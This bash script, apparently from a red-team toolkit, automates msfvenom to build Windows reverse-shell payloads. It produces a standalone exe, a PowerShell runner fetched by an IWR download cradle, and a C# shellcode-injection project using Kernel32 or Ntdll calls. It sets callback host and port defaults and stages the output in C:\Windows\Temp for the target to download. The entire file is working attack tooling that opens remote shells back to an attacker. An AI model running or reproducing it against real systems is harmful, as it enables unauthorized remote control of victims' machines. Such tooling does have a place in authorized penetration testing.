#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

prepare_msfvenom() {
    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi 
}

get_meterpreter_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_format ]]; then
        payload_format="exe"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.exe"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    local cmd="msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f $payload_format -o $payload_output"
    echo "$cmd"
    eval "$cmd"
    if [[ $payload_format == "exe" ]]; then
        generate_windows_download "$payload_output" "C:\\Windows\\Temp\\$payload_output"
    fi
}

get_ps1_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.txt"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f ps1 -o $payload_output >> $trail_log
    local payload=$(cat $payload_output)
    cp $SCRIPTDIR/../ps1/msfvenom_runner.ps1 .
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' msfvenom_runner.ps1    
    generate_iwr_cradle "msfvenom_runner.ps1"
}

get_msfrunner_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shellcode.txt"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="Kernel32"
    fi
    if [[ -z $target_src_dir ]]; then
        target_src_dir="msfrunner"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f csharp -o $payload_output >> $trail_log
    if [[ -d $target_src_dir ]]; then
        rm -rf $target_src_dir
    fi
    cp -rf $SCRIPTDIR/../cs/msfrunner .
    mv msfrunner $target_src_dir
    mv $target_src_dir/msfrunner.csproj $target_src_dir/$target_src_dir.csproj
    local payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramNtdll.cs
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramKernel32.cs
    if [[ $InjectionMethod == "Kernel32" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Kernel32/g' $target_src_dir/Program.cs
    elif [[ $InjectionMethod == "Ntdll" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Ntdll/g' $target_src_dir/Program.cs
    fi
    build_dotnet "$target_src_dir"
    if [[ -f $target_zip_file ]]; then
        unzip -o $target_zip_file
    fi
    if [[ -f $target_build_dir/$target_src_dir.exe ]]; then
        generate_windows_download "$target_build_dir\\$target_src_dir.exe" "C:\\Windows\\Temp\\$target_src_dir.exe"
    fi
    echo "c:\\Windows\\Temp\\$target_src_dir.exe"
}